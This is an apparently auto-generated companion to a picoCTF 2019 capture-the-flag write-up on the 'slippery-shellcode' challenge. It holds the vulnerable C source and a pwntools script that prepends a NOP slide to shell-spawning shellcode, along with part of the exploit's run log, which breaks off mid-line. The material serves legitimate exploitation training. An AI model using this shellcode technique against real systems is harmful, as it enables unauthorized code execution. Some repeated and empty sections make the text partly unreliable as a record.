# slippery-shellcode

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DBFC490377317C7C`
> Repository: Dvd848/CTFs
> Original path: 2019_picoCTF/slippery-shellcode.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/slippery-shellcode.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `shellcode`
**Platform:** picoCTF
**Difficulty:** 

## Description

This program is a little bit more tricky. Can you spawn a shell and use that to read the flag.txt?

## Concept

This program is a little bit more tricky. Can you spawn a shell and use that to read the flag.txt?

## Objective

Reproduce the documented solution for slippery-shellcode and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Description:
- Solution:

## Tools

python, pwntools

## Phases

### analysis: Description:

This program is a little bit more tricky. Can you spawn a shell and use that to read the flag.txt?

```c
#include 
#include 
#include 
#include 
#include 

#define BUFSIZE 512
#define FLAGSIZE 128

void vuln(char *buf){
  gets(buf);
  puts(buf);
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  // Set the gid to the effective gid
  // this prevents /bin/sh from dropping the privileges
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  char buf[BUFSIZE];

  puts("Enter your shellcode:");
  vuln(buf);

  puts("Thanks! Executing from a random location now...");

  int offset = (rand() % 256) + 1;
  
  ((void (*)())(buf+offset))();

  puts("Finishing Executing Shellcode. Exiting now...");
  
  return 0;
}
```

### exploitation: Solution:

This challenge is similar to last year's shellcode. The difference is that last year the program jumped to the start of the buffer, and this year it jumps to a random location within the first 256 bytes of the buffer. So, to overcome this, we prepend a *nop slide* to our shellcode. In other words, our payload will look like: It doesn't matter where we fall within the nop-slide, we will execute nops until we get to the shellcode. The script: Output:

```python
# First, generate a pwntools template using:
# pwn template --host 2019shell1.picoctf.com --user dvdalt --path /problems/slippery-shellcode_1_56175d41b0400eb642e2d2f0658b0506/vuln

#===========================================================
#                    EXPLOIT GOES HERE
#===========================================================
# Arch:     i386-32-little
# RELRO:    Partial RELRO
# Stack:    Canary found
# NX:       NX disabled
# PIE:      No PIE (0x8048000)
# RWX:      Has RWX segments

if shell is not None:
    shell.set_working_directory(os.path.dirname(remote_path))

io = start()

shellcode = asm(shellcraft.sh())
io.recvuntil("Enter your shellcode:")
payload = fit({256: shellcode}, filler = asm(shellcraft.nop()))
io.sendline(payload)

io.interactive()
```

**Expected:** nop;nop;nop;...;nop;shellcode;
...
root@kali:/media/sf_CTFs/pico/slippery-shellcode# python exploit.py
[*] '/media/sf_CTFs/pico/slippery-shellcode/vuln'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    Canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
[+] Connecting to 2019shell1.picoctf.com on port 22: Done
[*] dvdalt@2019shell1.picoctf.com:
    Distro    Ubuntu 18.04
    OS:       linux
    Arch:     amd64
    Version:  4.15.0
    ASLR:     Enabled
[+] Opening new channel: 'pwd': Done
[+] Receiving all data: Done (13B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/tmp/tmp.YEGLF5P9Cq'
[+] Opening new channel: 'ln -s /home/dvdalt/* .': Done
[+] Receiving all data: Done (0B)
[*] Closed SSH channel with 2019shell1.picoctf.com
[*] Working directory: '/problems/slippery-shellcode_1_56175d41b0400eb642e2d2f0658b0506'
[+] Starting remote process '/problems/slippery-shellcode_1_56175d41b0400eb642e2d2f0658b0506/vuln' on 2019s

## Source

- Repository: `Dvd848/CTFs`
- Path: `2019_picoCTF/slippery-shellcode.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2019_picoCTF/slippery-shellcode.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
